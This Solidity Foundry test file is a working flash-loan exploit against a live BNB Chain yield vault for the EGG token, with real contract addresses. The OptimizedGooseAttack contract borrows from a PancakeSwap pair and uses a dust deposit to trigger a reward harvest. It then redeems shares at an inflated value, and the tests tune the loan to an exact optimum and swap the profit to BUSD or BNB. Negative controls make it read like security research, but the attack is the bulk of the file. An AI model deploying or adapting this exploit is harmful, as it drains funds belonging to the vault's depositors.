// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.20;

import "forge-std/Test.sol";
import "forge-std/console2.sol";

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWETH is IERC20Like { function withdraw(uint256) external; }
interface IVaultChef {
    function deposit(uint256 pid, uint256 amount) external;
    function withdraw(uint256 pid, uint256 amount) external;
    function userInfo(uint256, address) external view returns (uint256 shares, uint256 rewardDebt);
}
interface IStrategyLike {
    function wantLockedTotal() external view returns (uint256);
    function sharesTotal() external view returns (uint256);
    function paused() external view returns (bool);
    function earn() external;
}
interface IMasterChef {
    function pendingEgg(uint256 pid, address user) external view returns (uint256);
    function userInfo(uint256 pid, address user) external view returns (uint256 amount, uint256 rewardDebt);
}
interface IUniV2Pair {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}
interface IRouterV1 {
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory);
    function swapExactTokensForTokens(uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint256[] memory);
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
}

contract OptimizedGooseAttack {
    address constant EGG = 0xF952Fc3ca7325Cc27D15885d37117676d25BfdA6;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    address constant VAULT = 0x3F648151f5D591718327aA27d2EE25edF1b435D8;
    address constant PAIR1 = 0xd1B59D11316E87C3a0A069E80F590BA35cD8D8D3; // V1 WBNB/EGG
    address constant PAIR2 = 0x19e7cbECDD23A16DfA5573dF54d98F7CaAE03019; // V1 BUSD/EGG
    address constant ROUTER = 0x05fF2B0DB69458A0750badebc4f9e13aDd608C7F; // Pancake V1 router
    uint256 constant DUST_DEPOSIT = 1e12; // 0.000001 EGG to trigger harvest and mint >0 shares
    address public owner;
    uint256 public borrowed;
    uint256 public firstWithdraw;
    uint256 public finalWithdraw;
    uint256 public repaid;

    constructor(address _owner) { owner = _owner; }

    function attack(uint256 amount, bool doSwap) external {
        require(msg.sender == owner, "owner");
        IERC20Like(EGG).approve(VAULT, type(uint256).max);
        IUniV2Pair(PAIR1).swap(0, amount, address(this), hex"01");
        uint256 profit = IERC20Like(EGG).balanceOf(address(this));
        if (doSwap) {
            address[] memory path = new address[](2);
            path[0] = EGG; path[1] = BUSD;
            IERC20Like(EGG).approve(ROUTER, profit);
            IRouterV1(ROUTER).swapExactTokensForTokens(profit, 0, path, owner, block.timestamp);
        } else {
            IERC20Like(EGG).transfer(owner, profit);
        }
    }

    function pancakeCall(address, uint256, uint256 amount1, bytes calldata data) external {
        require(msg.sender == PAIR1, "only pair");
        require(data.length > 0, "data");
        borrowed = amount1;
        // deposit 1: triggers MasterChef harvest of pending EGG into strategy as idle EGG
        IVaultChef(VAULT).deposit(60, DUST_DEPOSIT);
        // deposit 2: shares priced before _farm folds idle EGG + remaining principal into W
        IVaultChef(VAULT).deposit(60, amount1 - DUST_DEPOSIT);
        // single withdraw: redeems shares at the now-higher W
        IVaultChef(VAULT).withdraw(60, type(uint256).max);
        uint256 bal = IERC20Like(EGG).balanceOf(address(this));
        // Pancake V1 pair fee 0.2%: repay = ceil(A*1000/998)
        uint256 owed = (amount1 * 1000 + 997) / 998;
        repaid = owed;
        require(bal >= owed, "insufficient to repay");
        IERC20Like(EGG).transfer(PAIR1, owed);
    }

    // Negative-control helper: single deposit (no second deposit to fold idle)
    function singleDepositAttack(uint256 amount) external {
        require(msg.sender == owner, "owner");
        IERC20Like(EGG).approve(VAULT, type(uint256).max);
        IVaultChef(VAULT).deposit(60, amount);
        IVaultChef(VAULT).withdraw(60, type(uint256).max);
        IERC20Like(EGG).transfer(owner, IERC20Like(EGG).balanceOf(address(this)));
    }
}

contract OptimizedGooseTest is Test {
    address constant EGG = 0xF952Fc3ca7325Cc27D15885d37117676d25BfdA6;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
    address constant VAULT = 0x3F648151f5D591718327aA27d2EE25edF1b435D8;
    address constant STRAT = 0x09806632AAbc99ae43a8644f336F38f9F559B26B;
    address constant PAIR1 = 0xd1B59D11316E87C3a0A069E80F590BA35cD8D8D3;
    address constant PAIR2 = 0x19e7cbECDD23A16DfA5573dF54d98F7CaAE03019;
    address constant MC = 0xe70E9185F5ea7Ba3C5d63705784D8563017f2E57;
    uint256 constant PINNED = 140736220;

    receive() external payable {}
    function setUp() public {
        vm.createSelectFork("https://bsc-rpc.publicnode.com", PINNED);
    }
    function _state() internal view returns (uint256 W, uint256 S, uint256 pending, uint256 idle) {
        W = IStrategyLike(STRAT).wantLockedTotal();
        S = IStrategyLike(STRAT).sharesTotal();
        pending = IMasterChef(MC).pendingEgg(25, STRAT);
        idle = IERC20Like(EGG).balanceOf(STRAT);
    }

    function test_optimized_fork() public {
        (uint256 W0, uint256 S0, uint256 R0, uint256 idle0) = _state();
        OptimizedGooseAttack e = new OptimizedGooseAttack(address(this));
        uint256 A = 6_319_664_561_920_243_505_149_706; // exact optimum wei
        uint256 g0 = gasleft();
        e.attack(A, false);
        uint256 gasUsed = g0 - gasleft();
        uint256 profit = IERC20Like(EGG).balanceOf(address(this));
        (uint256 W1, uint256 S1, uint256 R1, uint256 idle1) = _state();
        console2.log("borrowed", A);
        console2.log("firstWithdraw", e.firstWithdraw());
        console2.log("finalWithdraw", e.finalWithdraw());
        console2.log("repaid", e.repaid());
        console2.log("profit EGG", profit);
        console2.log("gas used attack", gasUsed);
        console2.log("W before/after", W0, W1);
        console2.log("S before/after", S0, S1);
        console2.log("pending before", R0);
        console2.log("pending after", R1);
        console2.log("idle after", idle1);
        // check user dust shares
        (uint256 sh, ) = IVaultChef(VAULT).userInfo(60, address(e));
        console2.log("residual attacker shares", sh);
        require(profit > 8600e18, "profit too low");
    }

    function test_optimized_with_exit_swap() public {
        OptimizedGooseAttack e = new OptimizedGooseAttack(address(this));
        uint256 A = 6_319_664_561_920_243_505_149_706;
        uint256 g0 = gasleft();
        e.attack(A, true);
        uint256 gasUsed = g0 - gasleft();
        uint256 busd = IERC20Like(BUSD).balanceOf(address(this));
        console2.log("BUSD received after exit swap", busd);
        console2.log("gas used with swap", gasUsed);
        require(busd > 8_000_000_000_000_000_000, "BUSD too low");
    }


    function test_gas_and_bnb_exit() public {
        uint256 g0 = gasleft();
        OptimizedGooseAttack e = new OptimizedGooseAttack(address(this));
        uint256 gDeploy = g0 - gasleft();
        uint256 A = 6_319_664_561_920_243_505_149_706;
        uint256 g1 = gasleft();
        e.attack(A, false);
        uint256 gAttack = g1 - gasleft();
        uint256 profit = IERC20Like(EGG).balanceOf(address(this));
        console2.log("deploy gas", gDeploy);
        console2.log("attack gas", gAttack);
        // swap EGG to BNB via router V1
        address[] memory path = new address[](2);
        path[0] = EGG; path[1] = WBNB;
        IERC20Like(EGG).approve(0x05fF2B0DB69458A0750badebc4f9e13aDd608C7F, profit);
        uint256 g2 = gasleft();
        uint256 bnbBefore = address(this).balance;
        IRouterV1(0x05fF2B0DB69458A0750badebc4f9e13aDd608C7F).swapExactTokensForETH(profit, 0, path, address(this), block.timestamp);
        uint256 bnbOut = address(this).balance - bnbBefore;
        console2.log("swap gas", g2 - gasleft());
        console2.log("BNB out", bnbOut);
        console2.log("total gas deploy+attack+swap", gDeploy + gAttack + (g2 - gasleft()));
        require(bnbOut > 0, "no bnb");
    }

    function test_negative_control_preharvest_optimized() public {
        vm.prank(VAULT);
        IStrategyLike(STRAT).earn();
        (uint256 W0, uint256 S0, uint256 R0, ) = _state();
        console2.log("after earn pending", R0);
        OptimizedGooseAttack e = new OptimizedGooseAttack(address(this));
        uint256 A = 6_319_664_561_920_243_505_149_706;
        deal(EGG, address(e), 50_000e18, false); // buffer for repayment
        uint256 g0 = gasleft();
        e.attack(A, false);
        console2.log("neg gas", g0 - gasleft());
        uint256 bal = IERC20Like(EGG).balanceOf(address(this));
        console2.log("neg preharvest final EGG", bal);
        require(bal < 50_000e18, "unexpected profit");
    }

    function test_negative_control_second_attack_optimized() public {
        OptimizedGooseAttack e1 = new OptimizedGooseAttack(address(this));
        uint256 A = 6_319_664_561_920_243_505_149_706;
        e1.attack(A, false);
        uint256 firstProfit = IERC20Like(EGG).balanceOf(address(this));
        console2.log("first profit", firstProfit);
        OptimizedGooseAttack e2 = new OptimizedGooseAttack(address(this));
        deal(EGG, address(e2), 50_000e18, false);
        e2.attack(A, false);
        uint256 bal2 = IERC20Like(EGG).balanceOf(address(this));
        console2.log("second attack net delta vs buffer", int256(bal2) - int256(50_000e18));
        require(bal2 < 50_000e18, "second attack unexpectedly profitable");
    }

    function test_negative_control_single_deposit() public {
        OptimizedGooseAttack e = new OptimizedGooseAttack(address(this));
        uint256 A = 1_000_000e18;
        deal(EGG, address(e), A, false);
        e.singleDepositAttack(A);
        uint256 bal = IERC20Like(EGG).balanceOf(address(this));
        console2.log("single deposit final vs initial", bal, A);
        require(bal < A, "single deposit should lose entrance fee");
    }
}
